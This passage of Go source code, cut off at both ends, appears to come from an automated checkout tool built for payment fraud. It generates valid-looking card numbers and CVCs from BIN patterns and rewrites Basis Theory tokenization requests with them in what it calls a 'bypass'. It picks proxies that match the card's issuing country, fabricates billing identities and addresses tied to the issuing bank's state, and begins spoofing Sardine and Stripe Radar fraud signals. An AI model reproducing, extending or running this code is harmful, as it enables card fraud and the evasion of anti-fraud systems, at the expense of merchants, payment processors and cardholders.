	s := strings.TrimRight(strings.ToLower(number), "x")
	for len(s) < length-1 {
		s += string(btRandDigit())
	}
	s = strings.TrimRight(strings.ToLower(s), "x")
	// Extension VCpEZY sums digit pairs over length-1 positions. Mask digits to
	// 0..9 (and replace stray non-digits by random digits) so a non-digit can
	// never yield a byte outside '0'..'9' for the check digit.
	masked := make([]byte, length-1)
	for i := 0; i < length-1; i++ {
		c := byte('0')
		if i < len(s) {
			c = s[i]
		}
		if c < '0' || c > '9' {
			c = btRandDigit()
		}
		masked[i] = c
	}
	// Sum double every other digit from the right (positions that will sit
	// immediately left of the check digit), adding the other digits plain.
	sum := 0
	for i := length - 2; i >= 0; i -= 2 {
		d := int(masked[i]-'0') * 2
		if d > 9 {
			d -= 9
		}
		sum += d
		if i-1 >= 0 {
			sum += int(masked[i-1] - '0')
		}
	}
	check := (10 - sum%10) % 10
	return string(masked) + string(byte('0'+check))
}

// btGeneratePAN mirrors t8CqQtd: Amex prefixes 34/37 use 15 digits (14 base
// + Luhn check); every other BIN uses 16 (15 base + Luhn check). An input
// already at the target length is kept (after x replacement) and its last
// digit is not recomputed.
func btGeneratePAN(base string) string {
	target := 15
	if len(base) >= 2 && (base[:2] == "34" || base[:2] == "37") {
		target = 14
	}
	if len(base) == target+1 {
		s := strings.TrimRight(strings.ToLower(base), "x")
		s = btFillWildcards(s)
		return btLuhnComplete(s, target+1)
	}
	// Keep up to target characters, drop anything outside [0-9x], strip
	// trailing wildcards, then pad + Luhn-complete.
	s := base
	if len(s) > target {
		s = s[:target]
	}
	var clean []byte
	for i := 0; i < len(s); i++ {
		c := s[i]
		if (c >= '0' && c <= '9') || c == 'x' || c == 'X' {
			clean = append(clean, c)
		}
	}
	s = strings.TrimRight(strings.ToLower(string(clean)), "x")
	s = btFillWildcards(s)
	return btLuhnComplete(s, target+1)
}

// btGenerateCVC mirrors iPcZgx_: 4 digits when the PAN starts with 37,
// otherwise 3 digits (range 112-998 for 3, 1102-9998 for 4).
func btGenerateCVC(pan string) string {
	if strings.HasPrefix(pan, "37") {
		return fmt.Sprintf("%04d", randInt(1102, 9998))
	}
	return fmt.Sprintf("%03d", randInt(112, 998))
}

// btGenerateCard builds the full replacement card from a parsed BIN spec.
// Defaults: month random 01-12, year random currentYear+1..currentYear+9
// (4-digit), CVC generated. A generated year wider than the original year
// field is truncated to the original width.
func btGenerateCard(sp btBINSpec, origYear string) btCard {
	return btGenerateCardWidth(sp, len(origYear))
}

// btGenerateCardWidth is btGenerateCard with an explicit original-year width
// (4 when the body had no year field).
func btGenerateCardWidth(sp btBINSpec, origWidth int) btCard {
	pan := btGeneratePAN(sp.Number)
	month := sp.Month
	if month == "" {
		month = fmt.Sprintf("%02d", randInt(1, 12))
	}
	year := sp.Year
	if year == "" {
		now := time.Now().Year()
		year = fmt.Sprintf("%04d", now+1+randInt(0, 8))
	}
	if year != "" {
		// Extension truncates the generated year to the original year's
		// string width; default width is 4 when the original is absent.
		width := origWidth
		if width <= 0 {
			width = 4
		}
		if len(year) > width {
			year = year[len(year)-width:]
		}
	}
	cvc := sp.CVC
	if cvc == "" {
		cvc = btGenerateCVC(pan)
	}
	return btCard{Number: pan, Month: month, Year: year, CVC: cvc}
}

// btLineSep joins the fields of the masked "Basistheory: ..." log line.
func btMaskPAN(number string) string {
	if len(number) <= 8 {
		return maskCard(number)
	}
	return number[:4] + strings.Repeat("*", len(number)-8) + number[len(number)-4:]
}

// btCvcMarker returns the masked CVC marker used in normal logs.
func btCvcMarker(mode string) string {
	switch mode {
	case "gen":
		return "cvc:generated"
	case "cus":
		return "cvc:custom"
	case "nth":
		return "cvc:unchanged"
	default:
		return "cvc:removed"
	}
}

// btMaskedLine formats "5178********6058|09/2027|cvc:removed". It never
// includes the full PAN or any CVC digits.
func btMaskedLine(number, month, year, mode string) string {
	mm := strings.TrimLeft(month, "0")
	if mm == "" {
		mm = "0"
	}
	if len(mm) == 1 {
		mm = "0" + mm
	}
	yy := year
	if len(yy) == 4 {
		yy = yy[2:]
	}
	return btMaskPAN(number) + "|" + mm + "/" + yy + "|" + btCvcMarker(mode)
}

// btBodyTrigger reports whether a decoded JSON body hits the Basis Theory
// bypass trigger: data.number non-empty AND data.expiration_year non-empty,
// or data.cvc non-empty. Number-only bodies and expiry-only PATCH bodies do
// not trigger.
func btBodyTrigger(body map[string]any) bool {
	data, ok := body["data"].(map[string]any)
	if !ok || data == nil {
		return false
	}
	num, _ := data["number"].(string)
	year := btFieldString(data["expiration_year"])
	cvc, _ := data["cvc"].(string)
	if num != "" && year != "" {
		return true
	}
	return cvc != ""
}

func btFieldString(v any) string {
	switch t := v.(type) {
	case nil:
		return ""
	case string:
		return t
	case float64:
		if t == float64(int64(t)) {
			return strconv.FormatInt(int64(t), 10)
		}
		return strconv.FormatFloat(t, 'f', -1, 64)
	case int:
		return strconv.Itoa(t)
	case int64:
		return strconv.FormatInt(t, 10)
	case json.Number:
		return t.String()
	}
	return ""
}

// btApplyResult describes one outgoing BT body rewrite.
type btApplyResult struct {
	Applied bool
	BinSet  bool
	Mode    string
	Card    btCard
	Masked  string // masked "Basistheory: ..." line
}

// applyBTBypass rewrites a JSON body for a Basis Theory request. It returns
// the (possibly unchanged) body and a result describing the rewrite. When
// the trigger does not match, the original bytes are returned untouched.
func applyBTBypass(body []byte, cfg btBypassConfig) ([]byte, btApplyResult) {
	res := btApplyResult{}
	if !cfg.Enabled {
		return body, res
	}
	var obj map[string]any
	if err := json.Unmarshal(body, &obj); err != nil || obj == nil {
		return body, res
	}
	if !btBodyTrigger(obj) {
		return body, res
	}
	data, _ := obj["data"].(map[string]any)
	if data == nil {
		return body, res
	}
	// Untriggered (number-only or expiry-only) bodies pass through unchanged.
	// On trigger the extension always reports "Basistheory Bypass" and logs
	// the card; BIN generation happens only when data.number and
	// data.expiration_year are both present and a BIN spec was supplied.
	// CVC is always kept unchanged (effective mode "nth"); the body's original
	// data.cvc is never removed or replaced.
	mode := cfg.btEffectiveMode()
	sp := parseBTBINSpec(cfg.BINSpec)
	origYearRaw := data["expiration_year"]
	origYear := btFieldString(origYearRaw)
	origNumber, _ := data["number"].(string)
	origMonth := btFieldString(data["expiration_month"])
	origCVC, _ := data["cvc"].(string)
	var card btCard
	if sp.Number != "" {
		// Extension (lEVI8TA): with a BIN set, every triggered body gets the
		// generated card fields — POST /tokens, the expiry PATCH and the cvc
		// PATCH alike. A generated year wider than the body's original year is
		// truncated to the original width (default 4).
		card = btGenerateCardWidth(sp, btDefaultYearWidth(origYearRaw))
		monthNum, _ := strconv.Atoi(strings.TrimLeft(card.Month, "0"))
		yearNum, _ := strconv.Atoi(card.Year)
		data["number"] = card.Number
		data["expiration_month"] = monthNum
		data["expiration_year"] = yearNum
		res.BinSet = true
	} else {
		// Bin not set: original number / expiry stay unchanged; the log fields
		// fall back to "own" for absent fields, like the extension.
		num := origNumber
		if num == "" {
			num = "own"
		}
		month := origMonth
		if month == "" {
			month = "own"
		}
		year := origYear
		if year == "" {
			year = "own"
		}
		card = btCard{Number: num, Month: month, Year: year, CVC: origCVC}
	}
	// mode is always "nth": leave data.cvc untouched.
	res.Applied = true
	res.Mode = mode
	res.Card = card
	res.Masked = btMaskedLine(card.Number, card.Month, card.Year, mode)
	out, err := json.Marshal(obj)
	if err != nil {
		return body, btApplyResult{}
	}
	return out, res
}

// btRewrittenBody applies the bypass to one outgoing BT request body and
// appends the debug lines. It returns the body to send and the result.
func (r *whopRun) btRewriteBody(body []byte, cfg btBypassConfig) ([]byte, btApplyResult) {
	out, res := applyBTBypass(body, cfg)
	if !res.Applied {
		return out, res
	}
	if !res.BinSet {
		r.debugf("Bin not set, not generating card!")
	}
	r.debugf("BasisTheory: %s", res.Masked)
	r.debugf("Basistheory Bypass")
	if !res.BinSet && res.Card.Number == "" {
		// CVC-only body: nothing card-shaped to summarise.
		r.btLast = &btBypassSummary{Applied: true, Mode: res.Mode}
		return out, res
	}
	r.btLast = &btBypassSummary{
		Applied: true, BIN: res.BinSet, Mode: res.Mode,
		Last4: last4Of(res.Card.Number), Month: res.Card.Month,
		Year: res.Card.Year, Length: len(res.Card.Number),
	}
	return out, res
}

func last4Of(s string) string {
	if len(s) <= 4 {
		return s
	}
	return s[len(s)-4:]
}

// isAllDigits reports whether s is non-empty ASCII digits.
func isAllDigits(s string) bool {
	if s == "" {
		return false
	}
	for i := 0; i < len(s); i++ {
		if s[i] < '0' || s[i] > '9' {
			return false
		}
	}
	return true
}

// ── Egress check, BIN lookup (reference L1548-1678) ────────────────────────

type proxyCheckResult struct {
	ip      string
	country string
	errMsg  string
}

type ttlCache[K comparable, V any] struct {
	mu sync.Mutex
	m  map[K]ttlEntry[V]
}

type ttlEntry[V any] struct {
	expires time.Time // zero = permanent
	val     V
	ok      bool
}

func newTTLCache[K comparable, V any]() *ttlCache[K, V] {
	return &ttlCache[K, V]{m: map[K]ttlEntry[V]{}}
}

func (c *ttlCache[K, V]) get(k K) (V, bool) {
	c.mu.Lock()
	defer c.mu.Unlock()
	e, found := c.m[k]
	if !found {
		var zero V
		return zero, false
	}
	if !e.expires.IsZero() && time.Now().After(e.expires) {
		delete(c.m, k)
		var zero V
		return zero, false
	}
	return e.val, true
}

func (c *ttlCache[K, V]) put(k K, v V, ttl time.Duration) {
	c.mu.Lock()
	defer c.mu.Unlock()
	e := ttlEntry[V]{val: v, ok: true}
	if ttl > 0 {
		e.expires = time.Now().Add(ttl)
	}
	c.m[k] = e
}

var proxyCheckCache = newTTLCache[string, proxyCheckResult]()
var binCache = newTTLCache[string, binInfo]()

// checkProxy fetches egress IP + country THROUGH the proxy (or host egress when
// proxy is nil) via ipinfo.io. Cached 600s keyed on the proxy string.
func checkProxy(ctx context.Context, proxy *url.URL) proxyCheckResult {
	key := "<none>"
	if proxy != nil {
		key = proxy.String()
	}
	if v, ok := proxyCheckCache.get(key); ok {
		return v
	}
	var res proxyCheckResult
	resp, err := plainDo(ctx, proxy, http.MethodGet, "https://ipinfo.io/json", nil, nil, 15*time.Second)
	if err != nil {
		res = proxyCheckResult{errMsg: scrubCreds(err.Error())}
	} else if resp.status == 200 {
		if data, ok := resp.jsonMap(); ok {
			res.ip = strField(data, "ip")
			res.country = strings.ToUpper(strField(data, "country"))
		} else {
			res = proxyCheckResult{errMsg: "invalid JSON from ipinfo.io"}
		}
	} else {
		res = proxyCheckResult{errMsg: fmt.Sprintf("HTTP %d", resp.status)}
	}
	proxyCheckCache.put(key, res, 600*time.Second)
	return res
}

// ── Proxy pool (health-check + selection) ───────────────────────────────────

type proxyCandidate struct {
	Index   int
	Proxy   *url.URL
	Display string
	Egress  proxyCheckResult
	Healthy bool
}

type proxyPool struct {
	Candidates []*proxyCandidate
	Selected   *proxyCandidate // nil = direct
	Direct     bool            // selected no proxy (none supplied, or all unhealthy)
	Warned     bool
}

// buildProxyPool health-checks every proxy via ipinfo.io (in order) and fills
// candidates with status. It does not select; call selectProxy for that.
func buildProxyPool(ctx context.Context, proxies []*url.URL, check func(context.Context, *url.URL) proxyCheckResult) *proxyPool {
	pool := &proxyPool{}
	for i, p := range proxies {
		disp := maskProxy(p.String())
		c := &proxyCandidate{Index: i + 1, Proxy: p, Display: disp}
		var eg proxyCheckResult
		if check != nil {
			eg = check(ctx, p)
		} else {
			eg = checkProxy(ctx, p)
		}
		c.Egress = eg
		c.Healthy = eg.ip != "" && eg.errMsg == ""
		pool.Candidates = append(pool.Candidates, c)
	}
	return pool
}

// selectProxy picks the first healthy candidate whose egress country matches
// the card BIN country (when known), else the first healthy candidate. When
// no candidate is healthy it returns nil and the caller warns and uses direct.
func (p *proxyPool) selectProxy(binCountry string) *proxyCandidate {
	binCountry = strings.ToUpper(strings.TrimSpace(binCountry))
	var firstHealthy *proxyCandidate
	for _, c := range p.Candidates {
		if !c.Healthy {
			continue
		}
		if firstHealthy == nil {
			firstHealthy = c
		}
		if binCountry != "" && c.Egress.country == binCountry {
			p.Selected = c
			p.Direct = false
			return c
		}
	}
	p.Selected = firstHealthy
	p.Direct = firstHealthy == nil
	return firstHealthy
}

// nextHealthy returns the next healthy candidate after the given proxy (used
// for the single pre-session rotation), or nil.
func (p *proxyPool) nextHealthy(after *url.URL) *proxyCandidate {
	if p == nil || len(p.Candidates) == 0 {
		return nil
	}
	start := 0
	curKey := ""
	if after != nil {
		curKey = after.String()
	}
	for i, c := range p.Candidates {
		if c.Proxy.String() == curKey {
			start = i + 1
			break
		}
	}
	for _, c := range p.Candidates[start:] {
		if c.Healthy && c.Proxy.String() != curKey {
			return c
		}
	}
	// Wrap to candidates before the current one (never the same proxy).
	for _, c := range p.Candidates[:start] {
		if c.Healthy && c.Proxy.String() != curKey {
			return c
		}
	}
	return nil
}

// renderProxyTable writes the B&W candidate table (header + one row per
// candidate). Used by the main preflight and by tests.
func renderProxyTable(w io.Writer, pool *proxyPool, binCountry string) {
	if w == nil || pool == nil {
		return
	}
	// Header: "#" right-aligned in 2 cols (matches the "      %2d" data rows).
	fmt.Fprintf(w, "      %2s  %s  %s  %s  %s\n", "#", padRight("PROXY", 38), padRight("EGRESS", 13), padRight("COUNTRY", 7), "STATUS")
	for _, c := range pool.Candidates {
		st := tagOK + " healthy"
		if !c.Healthy {
			st = tagFail + " unhealthy (" + truncRunes(orDash(c.Egress.errMsg), 40) + ")"
		} else if binCountry != "" && c.Egress.country == strings.ToUpper(binCountry) {
			st = tagOK + " healthy · matches card country"
		}
		eg := c.Egress.ip
		if eg == "" {
			eg = "-"
		}
		ctry := c.Egress.country
		if ctry == "" {
			ctry = "--"
		}
		fmt.Fprintf(w, "      %2d  %s  %s  %s  %s\n", c.Index, padRight(truncRunes(c.Display, 38), 38), padRight(eg, 13), padRight(ctry, 7), st)
	}
}

// proxyDisplay returns the proxy string for display, falling back to raw.
func proxyDisplay(u *url.URL, raw string) string {
	if u != nil {
		return u.String()
	}
	return strings.TrimSpace(raw)
}

// authoritativeBillingCountry returns the billing country for a run: the card
// BIN country when resolved, else US. The proxy egress country and the
// session's own country never override it (they only produce warnings).
func authoritativeBillingCountry(binCountry string) string {
	if c := strings.ToUpper(strings.TrimSpace(binCountry)); c != "" {
		return c
	}
	return "US"
}

// sortedKeys returns the sorted keys of a set map (debug/warning text).
func sortedKeys(m map[string]bool) []string {
	out := make([]string, 0, len(m))
	for k := range m {
		out = append(out, k)
	}
	sort.Strings(out)
	return out
}

// sortedMapKeys returns the sorted keys of a generic map (debug).
func sortedMapKeys(m map[string]any) []string {
	out := make([]string, 0, len(m))
	for k := range m {
		out = append(out, k)
	}
	sort.Strings(out)
	return out
}

type binInfo struct {
	Country  string
	Bank     string
	Brand    string
	Type     string
	Scheme   string
	Provider string
}

// Valid reports whether the BIN record carries a resolved country.
func (b binInfo) Valid() bool { return strings.TrimSpace(b.Country) != "" }

func normStr(v any) string {
	if v == nil {
		return ""
	}
	s := strings.TrimSpace(pyStr(v))
	return s
}

func parseBinlist(data map[string]any) binInfo {
	country := strings.ToUpper(normStr(asMap(data["country"])["alpha2"]))
	if country == "" {
		country = ""
	}
	return binInfo{
		Country: country,
		Bank:    normStr(asMap(data["bank"])["name"]),
		Brand:   normStr(data["brand"]),
		Scheme:  normStr(data["scheme"]),
		Type:    normStr(data["type"]),
	}
}

func parseAntipublic(data map[string]any) binInfo {
	country := normStr(data["country_code"])
	if country == "" {
		country = normStr(data["countryCode"])
	}
	// 'brand' field is the scheme (VISA/MC), 'level' is the tier.
	return binInfo{
		Country: strings.ToUpper(country),
		Bank:    normStr(data["bank"]),
		Brand:   normStr(data["level"]),
		Scheme:  normStr(data["brand"]),
		Type:    normStr(data["type"]),
	}
}

func parseHandyAPI(data map[string]any) (binInfo, bool) {
	status := strings.ToUpper(normStr(data["Status"]))
	if status != "SUCCESS" && status != "" {
		return binInfo{}, false
	}
	return binInfo{
		Country: strings.ToUpper(normStr(asMap(data["Country"])["A2"])),
		Bank:    normStr(data["Issuer"]),
		Brand:   normStr(data["CardTier"]),
		Scheme:  normStr(data["Scheme"]),
		Type:    normStr(data["Type"]),
	}, true
}

type binProvider struct {
	name   string
	urlTpl string
	parse  func(map[string]any) (binInfo, bool)
}

var binProviders = []binProvider{
	{"binlist.net", "https://lookup.binlist.net/{bin}", func(d map[string]any) (binInfo, bool) { return parseBinlist(d), true }},
	{"antipublic", "https://bins.antipublic.cc/bins/{bin}", func(d map[string]any) (binInfo, bool) { return parseAntipublic(d), true }},
	{"handyapi", "https://data.handyapi.com/bin/{bin}", parseHandyAPI},
}

// lookupBin tries each provider in order until one returns a country.
// Successes are cached permanently; failures for 300s.
func lookupBin(ctx context.Context, cardNumber string) binInfo {
	binDigits := cardNumber
	if len(binDigits) > 8 {
		binDigits = binDigits[:8]
	}
	if v, ok := binCache.get(binDigits); ok {
		return v
	}
	for _, p := range binProviders {
		rawURL := strings.ReplaceAll(p.urlTpl, "{bin}", binDigits)
		resp, err := plainDo(ctx, nil, http.MethodGet, rawURL,
			map[string]string{"Accept-Version": "3", "Accept": "application/json"}, nil, 10*time.Second)
		if err != nil || resp.status != 200 {
			continue
		}
		data, ok := resp.jsonMap()
		if !ok {
			continue
		}
		parsed, ok := p.parse(data)
		if !ok || parsed.Country == "" {
			continue
		}
		parsed.Provider = p.name
		binCache.put(binDigits, parsed, 0)
		return parsed
	}
	empty := binInfo{}
	binCache.put(binDigits, empty, 300*time.Second)
	return empty
}

// ── Name / address / phone generation (reference L2610-2940) ────────────────

func generatePhone(country, state string) string {
	switch country {
	case "US":
		codes := usAreaCodes[state]
		if len(codes) == 0 {
			codes = usAreaCodes["NY"]
		}
		area := choice(codes)
		return fmt.Sprintf("+1%s%d%d", area, randInt(200, 999), randInt(1000, 9999))
	case "CA":
		area := choice([]string{"416", "437", "604", "778", "905", "289", "514", "438", "613", "343", "403", "587", "905"})
		return fmt.Sprintf("+1%s%d%d", area, randInt(200, 999), randInt(1000, 9999))
	case "GB":
		if state == "" {
			state = "England"
		}
		codes := ukAreaCodes[state]
		if len(codes) == 0 {
			codes = ukAreaCodes["England"]
		}
		area := choice(codes)
		var sb strings.Builder
		for i := 0; i < 7; i++ {
			sb.WriteByte(byte('0' + randInt(0, 9)))
		}
		return "+44" + area + sb.String()
	}
	cc := map[string]string{
		"DE": "+49", "FR": "+33", "ES": "+34", "IT": "+39", "NL": "+31",
		"AU": "+61", "BR": "+55", "MX": "+52", "IN": "+91", "JP": "+81",
		"KR": "+82", "SG": "+65",
	}[country]
	if cc == "" {
		return "" // unsupported country: caller omits phone
	}
	var sb strings.Builder
	for i := 0; i < 10; i++ {
		sb.WriteByte(byte('0' + randInt(0, 9)))
	}
	return cc + sb.String()
}

var reJpStreet = regexp.MustCompile(`^(\d+)(-\d+-\d+)(\s+)(.+)$`)
var reWestStreet = regexp.MustCompile(`^(\d+)(\s+)?(.+)$`)

// jitterStreetNumber varies the street number ±5 (Japanese block-lot: -1..+4
// on the first block) while keeping the street name intact.
func jitterStreetNumber(line1 string) string {
	if m := reJpStreet.FindStringSubmatch(line1); m != nil {
		base, _ := strconv.Atoi(m[1])
		n := base + randInt(-1, 4)
		if n < 1 {
			n = 1
		}
		return fmt.Sprintf("%d%s%s%s", n, m[2], m[3], m[4])
	}
	m := reWestStreet.FindStringSubmatch(line1)
	if m == nil {
		return line1
	}
	base, _ := strconv.Atoi(m[1])
	n := base + randInt(-5, 8)
	if n < 1 {
		n = 1
	}
	sep := m[2]
	if sep == "" {
		sep = " "
	}
	return fmt.Sprintf("%d%s%s", n, sep, m[3])
}

// maybeAddLine2 returns an apartment/suite line for ~40% of addresses.
func maybeAddLine2() string {
	if mrand.Float64() < 0.40 {
		style := choice([]string{"apt", "suite", "unit", "#"})
		n := randInt(1, 999)
		if style == "#" {
			return fmt.Sprintf("#%d", n)
		}
		return fmt.Sprintf("%s %d", style, n)
	}
	return ""
}

var streetNames = []string{
	"Main Street", "Oak Street", "Maple Street", "Cedar Street",
	"Park Avenue", "Washington Street", "Lake Street", "Hill Street",
	"Pine Street", "Elm Street", "Spring Street", "Church Street",
	"High Street", "Mill Street", "School Street", "Center Street",
	"North Street", "South Street", "Union Street", "Broadway",
}

type nominatimEntry struct {
	at   time.Time
	list []addrEntry
}

var nominatimCache = struct {
	mu sync.Mutex
	m  map[string]nominatimEntry
}{m: map[string]nominatimEntry{}}

// lookupRealAddress queries Nominatim for a real address in the city/state.
// If proxy is provided, the request is sent through it (same egress as the
// checkout client); otherwise it connects directly.
func lookupRealAddress(ctx context.Context, city, state, country string, proxy ...*url.URL) (addrEntry, bool) {
	var px *url.URL
	if len(proxy) > 0 {
		px = proxy[0]
	}
	key := city + "|" + state + "|" + country
	nominatimCache.mu.Lock()
	e, ok := nominatimCache.m[key]
	nominatimCache.mu.Unlock()
	if ok && time.Since(e.at) < 600*time.Second && len(e.list) > 0 {
		return choice(e.list), true
	}
	stateName := state
	if full, ok := stateNameToCode[strings.ToLower(state)]; ok && full == state {
		// state is a code; map to its name below
	}
	// state is a 2-letter code → full name (reverse of stateNameToCode).
	for name, code := range stateNameToCode {
		if code == state {
			stateName = name
			break
		}
	}
	street := choice(streetNames)
	query := fmt.Sprintf("%s, %s, %s, United States", street, city, stateName)
	u := orderedQuery("https://nominatim.openstreetmap.org/search",
		"q", query, "format", "json", "addressdetails", "1", "limit", "10", "countrycodes", country)
	resp, err := plainDo(ctx, px, http.MethodGet, u, map[string]string{"User-Agent": "checkout-engine/1.0"}, nil, 10*time.Second)
	if err != nil || resp.status != 200 {
		return addrEntry{}, false
	}
	arr, ok := resp.jsonAny()
	if !ok {
		return addrEntry{}, false
	}
	items, ok := arr.([]any)
	if !ok || len(items) == 0 {
		return addrEntry{}, false
	}
	var addrs []addrEntry
	for _, iv := range items {
		item, ok := iv.(map[string]any)
		if !ok {
			continue
		}
		addr := asMap(item["address"])
		road := strField(addr, "road")
		if road == "" {
			road = strField(addr, "pedestrian")
		}
		if road == "" {
			road = strField(addr, "path")
		}
		if road == "" {
			continue
		}
		resultStateCode := stateNameToCode[strings.ToLower(strings.TrimSpace(strField(addr, "state")))]
		if resultStateCode != "" && resultStateCode != state {
			continue
		}
		house := strField(addr, "house_number")
		line1 := ""
		if house != "" {
			line1 = house + " " + road
		} else {
			line1 = fmt.Sprintf("%d %s", randInt(10, 999), road)
		}
		cityName := strField(addr, "city")
		if cityName == "" {
			cityName = strField(addr, "town")
		}
		if cityName == "" {
			cityName = strField(addr, "village")
		}
		if cityName == "" {
			cityName = strField(addr, "hamlet")
		}
		if cityName == "" {
			cityName = city
		}
		stateCode := resultStateCode
		if stateCode == "" {
			stateCode = state
		}
		postal := strField(addr, "postcode")
		if postal == "" {
			continue
		}
		addrs = append(addrs, addrEntry{line1: line1, city: cityName, state: stateCode, postal: postal})
	}
	if len(addrs) == 0 {
		return addrEntry{}, false
	}
	nominatimCache.mu.Lock()
	nominatimCache.m[key] = nominatimEntry{at: time.Now(), list: addrs}
	nominatimCache.mu.Unlock()
	return choice(addrs), true
}

type fullAddress struct {
	Line1  string
	Line2  string
	City   string
	State  string
	Postal string
}

func generateAddress(country string) fullAddress {
	pool := addressPools[country]
	if len(pool) == 0 {
		pool = addressPools["US"]
	}
	if len(pool) == 0 {
		return fullAddress{Line1: fallbackAddress.line1, City: fallbackAddress.city, State: fallbackAddress.state, Postal: fallbackAddress.postal}
	}
	a := choice(pool)
	return fullAddress{
		Line1: jitterStreetNumber(a.line1), Line2: maybeAddLine2(),
		City: a.city, State: a.state, Postal: a.postal,
	}
}

// generateAddressForBIN biases US addresses toward the issuing bank's home
// state (BANK_STATE_MAP first substring match) and tries Nominatim for a real
// address in the pool city. An optional proxy routes the Nominatim lookup
// through the selected proxy.
func generateAddressForBIN(ctx context.Context, country string, bin binInfo, proxy ...*url.URL) fullAddress {
	var px *url.URL
	if len(proxy) > 0 {
		px = proxy[0]
	}
	pool := addressPools[country]
	if len(pool) == 0 {
		pool = addressPools["US"]
	}
	if len(pool) == 0 {
		return fullAddress{Line1: fallbackAddress.line1, City: fallbackAddress.city, State: fallbackAddress.state, Postal: fallbackAddress.postal}
	}
	bankLow := strings.ToLower(bin.Bank)
	if country == "US" && bankLow != "" {
		targetState := ""
		for _, k := range bankStateOrder {
			if strings.Contains(bankLow, k) {
				targetState = bankStateMap[k]
				break
			}
		}
		if targetState != "" {
			var statePool []addrEntry
			for _, a := range pool {
				if a.state == targetState {
					statePool = append(statePool, a)
				}
			}
			if len(statePool) > 0 {
				poolCity := statePool[0].city
				if real, ok := lookupRealAddress(ctx, poolCity, targetState, "us", px); ok {
					return fullAddress{Line1: real.line1, Line2: maybeAddLine2(), City: real.city, State: real.state, Postal: real.postal}
				}
				a := choice(statePool)
				return fullAddress{Line1: jitterStreetNumber(a.line1), Line2: maybeAddLine2(), City: a.city, State: a.state, Postal: a.postal}
			}
		}
	}
	a := choice(pool)
	return fullAddress{Line1: jitterStreetNumber(a.line1), Line2: maybeAddLine2(), City: a.city, State: a.state, Postal: a.postal}
}

var reTrailingDigits = regexp.MustCompile(`[0-9]+$`)

func isAlpha(s string) bool {
	for _, r := range s {
		if !unicode.IsLetter(r) {
			return false
		}
	}
	return true
}

func titleToken(s string) string {
	s = strings.ToLower(s)
	r := []rune(s)
	if len(r) > 0 {
		r[0] = unicode.ToUpper(r[0])
	}
	return string(r)
}

// deriveNameFromEmail derives a billing name from the email localpart; falls
// back to generateName(country) only when the localpart has no usable letters
// (empty localpart, digits/symbols only). Rules:
//   - cut a "+tag" suffix before "@"
//   - strip digits
//   - split on '.', '_', '-'
//   - keep tokens that contain letters; keep only the letters of each token
//   - title-case each token
//   - "juan.valle76" -> "Juan Valle"; "john@x" -> "John"; "jane_doe+promo@x" -> "Jane Doe"
func deriveNameFromEmail(email, country string) string {
	if email == "" || !strings.Contains(email, "@") {
		return generateName(country)
	}
	idx := strings.LastIndex(email, "@")
	local := strings.ToLower(email[:idx])
	if i := strings.Index(local, "+"); i >= 0 {
		local = local[:i]
	}
	local = reTrailingDigits.ReplaceAllString(local, "")
	fields := strings.FieldsFunc(local, func(r rune) bool {
		return r == '.' || r == '_' || r == '-'
	})
	var parts []string
	for _, f := range fields {
		var letters []rune
		for _, r := range f {
			if unicode.In(r, unicode.Latin, unicode.Greek, unicode.Cyrillic) { // keep Latin/Greek/Cyrillic letters; strip digits/symbols
				letters = append(letters, r)
			}
		}
		if len(letters) > 0 {
			parts = append(parts, titleToken(string(letters)))
		}
	}
	if len(parts) == 0 {
		return generateName(country)
	}
	return strings.Join(parts, " ")
}

func generateName(country string) string {
	pool := defaultNamePool
	if country != "" {
		if p, ok := namePools[country]; ok && len(p.first) > 0 && len(p.last) > 0 {
			pool = p
		}
	}
	return choice(pool.first) + " " + choice(pool.last)
}

// bankStateOrder mirrors BANK_STATE_MAP insertion order (Go maps are unordered;
// the reference picks the first substring match in dict order).
var bankStateOrder = []string{
	"chase", "jpmorgan", "j.p.", "bank of america", "bofa", "wells fargo", "wells",
	"citi", "citibank", "citizens", "capital one", "capitalone", "discover",
	"discover bank", "american express", "amex", "synchrony", "synchrony bank",
	"us bank", "u.s. bank", "pnc", "pnc bank", "truist", "truist bank",
	"fifth third", "fifth third bank", "keybank", "key", "regions", "regions bank",
	"bbva", "bbva usa", "compass", "compass bank", "merrick", "merrick bank",
	"credit one", "credit one bank", "barclays", "barclaycard", "hsbc", "hsbc bank",
	"td bank", "td bankna", "ally", "ally bank", "goldman", "goldman sachs",
	"first premier", "first premier bank", "milestone", "indigo", "total",
	"total card", "avant", "avant llc", "one main", "one main financial",
	"lendingclub", "navy federal", "nfcu", "penfed", "usaa", "suncoast", "navy",
	"armed forces",
}

// ── Fraud collectors (reference L2942-4761) ─────────────────────────────────
//
// Order (reference _fire_fraud_collectors): Sardine pixel → Sardine /v1/events
// (gzip + index-XOR) → Stripe Radar m.stripe.com beacon → mouse timings →
// Stripe.js load → Sardine DNS probe → q.stripe.com → feature gate → Segment
// analytics.js + cookie seeding.
//
// Simplification: the Sardine payload builder below is a compact, structurally
// plausible port (every tag the reference emits is present, with values derived
// from the same identity) rather than a line-for-line port of the ~200-line
// _sardine_build_payload and its probe helpers. The sdDt integrity tag and the
// gzip+XOR envelope are exact. A harvested sardine_signals.json template is
// used when present (fresh within 7 days), with dynamic fields patched.

// loadSardineTemplate loads a fresh harvested collector envelope, or nil.
func loadSardineTemplate(isMobile bool) map[string]any {
	path := filepath.Join(dataDir(), "sardine_signals.json")
	raw, err := os.ReadFile(path)
	if err != nil {
		return nil
	}
	var data map[string]any
	if err := json.Unmarshal(raw, &data); err != nil {
		return nil
	}
	harvested, _ := asNumber(data["harvested_at"])
	if harvested+7*24*3600 < float64(time.Now().Unix()) {
		return nil
	}
	templates := asMap(data["templates"])
	key := "desktop"
	if isMobile {
		key = "mobile"
	}
	env := asMap(templates[key])
	client := asSlice(env["client"])
	payload := asSlice(env["payload"])
	if len(client) == 0 || len(payload) < 50 {
		return nil
	}
	conv := func(list []any) [][]any {
		out := make([][]any, 0, len(list))
		for _, item := range list {
			if pair, ok := item.([]any); ok && len(pair) >= 2 {
				out = append(out, []any{pyStr(pair[0]), pyStr(pair[1])})
			}
		}
		return out
	}
	return map[string]any{
		"client":  conv(client),
		"payload": conv(payload),
		"headers": data["api_headers"],
	}
}

// alignIdentityWithTemplate makes the identity agree with the harvested
// template's WebGL strings (desktop only).
func alignIdentityWithTemplate(id *identity) {
	if id.IsMobile {
		return
	}
	tpl := loadSardineTemplate(false)
	if tpl == nil {
		return
	}
	pairs := map[string]string{}
	for _, p := range tpl["payload"].([][]any) {
		pairs[p[0].(string)] = p[1].(string)
	}
	if raw, ok := pairs["p209"]; ok && raw != "" {
		var p209 map[string]any
		if json.Unmarshal([]byte(raw), &p209) == nil {
